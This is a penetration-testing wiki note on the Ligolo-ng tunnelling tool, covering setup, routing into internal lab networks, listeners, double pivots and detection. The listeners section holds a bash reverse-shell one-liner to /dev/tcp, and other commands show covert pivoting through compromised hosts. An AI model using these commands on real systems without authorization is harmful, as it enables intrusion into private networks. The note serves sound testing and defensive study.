---
title: "Ligolo-ng"
created: 2026-12-25
updated: 2026-12-25
type: tool
tags: [tool, network, pivoting, linux, windows]
---

# Ligolo-ng

Ligolo-ng gives you a **route** into an internal network instead of a proxy. Your machine gets a virtual network interface, and every program that sends a packet there reaches the other side without knowing about a tunnel. No SOCKS, no [[Proxychains]].

The part on the pivot, the **agent**, needs no root or administrator rights. The part on your machine, the **proxy**, does, because it creates that interface. Everything below was run with version **0.9.3** (December 2026) in the lab network of [[Pivoting Basics]].

---

## How It Works

A **TUN interface** is a network interface made of software. A normal network driver puts packets on a wire. The TUN driver hands them to a program instead, through the file `/dev/net/tun`, and takes the program's answers back the same way. Ligolo-ng is that program:

![nmap sends a SYN into the TUN interface. The proxy turns it into an order for the agent, the agent calls connect, and only when that has worked does nmap get its SYN/ACK.](../Attachments/figures/ligolo-syn-to-connect.svg)

The proxy has a small TCP/IP stack of its own (from Google's gVisor) that does the handshakes and acknowledgements with your programs and turns packets into orders for the agent. Only the data goes through the tunnel, not your TCP packets, so there is no TCP inside TCP:

| Your program sends | The agent does | You get back |
|--------------------|----------------|--------------|
| TCP SYN | `connect()` to the target | SYN/ACK if it worked, RST if it was refused, **nothing** if it timed out (after 5 seconds) or the host was unreachable |
| UDP datagram | Sends the same data | The reply, if there is one, or ICMP port unreachable if the target refused it |
| ICMP echo request | Pings the target | An echo reply if the target is up |

Two things follow. Closed and filtered ports look different, as in a direct scan. And your raw packets never reach the target: the agent makes ordinary connections, so `nmap -sS` becomes a full TCP connect on the far side and shows up in the logs there.

---

## Set It Up

### 1. Start the proxy on your machine

```bash
sudo ./proxy -selfcert
```

It listens on port **11601**, with TLS. The first start asks whether to enable the web interface. Answer no unless you need it: the default login is `ligolo` / `password`.

```text
WARN Using default selfcert domain 'ligolo', beware of CTI, SOC and IoC!
INFO Listening on 0.0.0.0:11601
ligolo-ng » certificate_fingerprint
INFO TLS Certificate fingerprint for ligolo is: B0897E252B82F1A0...5CE776E6
```

### 2. Start the agent on the pivot

As any user, with the fingerprint from above:

```bash
./agent -connect 192.0.2.10:11601 -accept-fingerprint B0897E252B82F1A0...5CE776E6
```

`-ignore-cert` works too, but then anyone between you and the pivot can take over the tunnel. Use it only in a lab.

### 3. Choose the agent and look around

```text
ligolo-ng » session
? Specify a session : 1 - nobody@web - 192.0.2.45:37328
[Agent : nobody@web] » ifconfig
  eth0   192.0.2.45/24
  eth1   10.20.30.5/24
```

### 4. Create the interface, add the route, start

```text
[Agent : nobody@web] » interface_create --name lab-web
[Agent : nobody@web] » interface_add_route --name lab-web --route 10.20.30.0/24
[Agent : nobody@web] » tunnel_start --tun lab-web
```

`autoroute` asks for the same things in one dialog. Select only the **new** network there. If you also pick the one through which the agent reaches you (`192.0.2.0/24` here), you send the tunnel into itself.

### 5. Work as if you were there

```text
you$ ip route
10.20.30.0/24 dev lab-web
192.0.2.0/24  dev eth0 ...

you$ curl http://10.20.30.15/
files intranet

you$ nmap -n -Pn -p 80,81,8443 10.20.30.15
80/tcp   open     http
81/tcp   closed   hosts2-ns
8443/tcp filtered https-alt
```

---

## Finding Live Hosts

Here is the one trap of a TUN tunnel. As root, Nmap's host discovery also sends a TCP ACK, and the proxy's own network stack answers it with an RST for **every** address. Only `10.20.30.15` exists in this range:

```text
$ sudo nmap -n -sn 10.20.30.13-17
Nmap done: 5 IP addresses (5 hosts up)          <- wrong

$ sudo nmap -n -sn -PE 10.20.30.13-17
Nmap done: 5 IP addresses (1 host up)

$ nmap -n -sn --unprivileged 10.20.30.13-17
Nmap done: 5 IP addresses (1 host up)
```

Use **`-PE`** (ping only) or **`--unprivileged`** (real connections). The project's README asks for the same.

---

## Services on the Pivot's Own Loopback

A service on `127.0.0.1` of the pivot has no address you could route to. Ligolo-ng reserves the range **240.0.0.0/4** for this: whatever you send there goes to the agent's loopback.

```text
[Agent : nobody@web] » interface_add_route --name lab-web --route 240.0.0.1/32

you$ curl http://240.0.0.1:3000/        # = 127.0.0.1:3000 on web
```

---

## Listeners: the Way Back

For reverse shells and file downloads, the internal host has to reach **you**. A listener opens a port on the agent and carries each connection to your side:

```text
[Agent : nobody@web] » listener_add --addr 10.20.30.5:9001 --to 127.0.0.1:9001 --tcp
[Agent : nobody@web] » listener_list
```

```bash
nc -lvnp 9001                                          # you
bash -c 'bash -i >& /dev/tcp/10.20.30.5/9001 0>&1'     # on the internal host
```

`--addr` is the port on the pivot, `--to` is where it ends on your machine. Bind it to the inner address and not to `0.0.0.0`, so it isn't open on the outside too. Ports below 1024 need rights the agent usually doesn't have.

---

## Second Pivot

The file server also sits in `10.40.0.0/24`. It can't reach you, but it can reach `web`, so its agent connects through a listener there:

![The agent on the file server connects to a listener on the web server and reaches your proxy through the first tunnel. Your machine then has one interface and one route for each network.](../Attachments/figures/ligolo-second-pivot.svg)

```text
[Agent : nobody@web] » listener_add --addr 10.20.30.5:11601 --to 127.0.0.1:11601 --tcp

files$ ./agent -connect 10.20.30.5:11601 -accept-fingerprint B0897E25...

ligolo-ng » session                      <- choose the new agent
[Agent : svc@files] » interface_create --name lab-files
[Agent : svc@files] » interface_add_route --name lab-files --route 10.40.0.0/24
[Agent : svc@files] » tunnel_start --tun lab-files
```

```text
you$ ip route
10.20.30.0/24 dev lab-web
10.40.0.0/24  dev lab-files

you$ curl http://10.40.0.9:8080/
db admin
```

One interface per agent keeps the networks apart. If two networks use the same range, route single hosts (`--route 10.40.0.9/32`) to one of them.

---

## If the Pivot Can't Connect Out

Turn it around. The agent waits, and the proxy connects to it:

```bash
./agent -bind 0.0.0.0:4444                                         # pivot
```

```text
ligolo-ng » connect_agent --ip 192.0.2.45:4444                     # you
```

The proxy shows the agent's certificate fingerprint and asks `connect? (y/N)`. Compare it with the one the agent printed at its start.

---

## Common Failures

| Symptom | Cause | Fix |
|---------|-------|-----|
| Agent joined, but nothing answers | No route, or `tunnel_start` missing | `ip route`, `tunnel_list` |
| Every host in the range is up | Nmap's TCP ACK probe | `-PE` or `--unprivileged` |
| All connections hang after you added a route | The route covers the network the tunnel itself uses | Remove it: `interface_del_route` |
| `interface_create` fails | Proxy not started as root | `sudo`, or create the interface first with `ip tuntap add user $USER mode tun lab-web` |
| Certificate error on the agent | Fingerprint wrong, or the proxy made a new certificate. It keeps the old one in the folder `ligolo-selfcerts`, so this happens when you start it from another folder | `certificate_fingerprint` again |

---

## Detection and Defense

- **The certificate.** With `-selfcert` the server presents a self-signed certificate with subject and issuer `O=ligolo` and the name `ligolo`, valid for one year. The program warns about it at start. Search TLS logs for it, and don't stop there, because `-selfcert-domain` changes the name.
- **Port 11601** is the default. It is a hint, not a rule.
- **On the pivot:** an unknown Go program with one outgoing TLS connection that lives for hours and many short connections to inner hosts. With a listener, a server suddenly listens on a new port.
- **On the inner network:** one host opens connections to many ports and addresses, all of them complete `connect()` calls.

The defense is the same as for every tunnel: servers may only connect to named destinations, and inner networks only accept what they need from each host. The joint advisory **AA25-071A** by FBI, CISA and MS-ISAC lists Ligolo among the tools of the Medusa ransomware group, so finding an agent that no tester put there is an incident.

**After the test:** stop the listeners and agents (`listener_stop`, `kill`), delete the binaries on every hop and check that no process is left.

---

## Related Notes

- [[Pivoting Basics]] — the lab network, shapes and tool choice
- [[Chisel]] — SOCKS and port forwards over HTTP
- [[Nmap Live Host Discovery]] — what each discovery probe sends
- [[SSH Tunnels]]

## References

- [Ligolo-ng: README](https://github.com/nicocha30/ligolo-ng)
- [Ligolo-ng documentation: Quickstart](https://docs.ligolo.ng/Quickstart/), [Listeners](https://docs.ligolo.ng/Listeners/), [Localhost](https://docs.ligolo.ng/Localhost/), [Advanced pivoting](https://docs.ligolo.ng/sample/double/)
- [Linux kernel: Universal TUN/TAP device driver](https://docs.kernel.org/networking/tuntap.html)
- [FBI, CISA, MS-ISAC: Medusa Ransomware (AA25-071A)](https://ic3.gov/CSA/2025/250312.pdf)
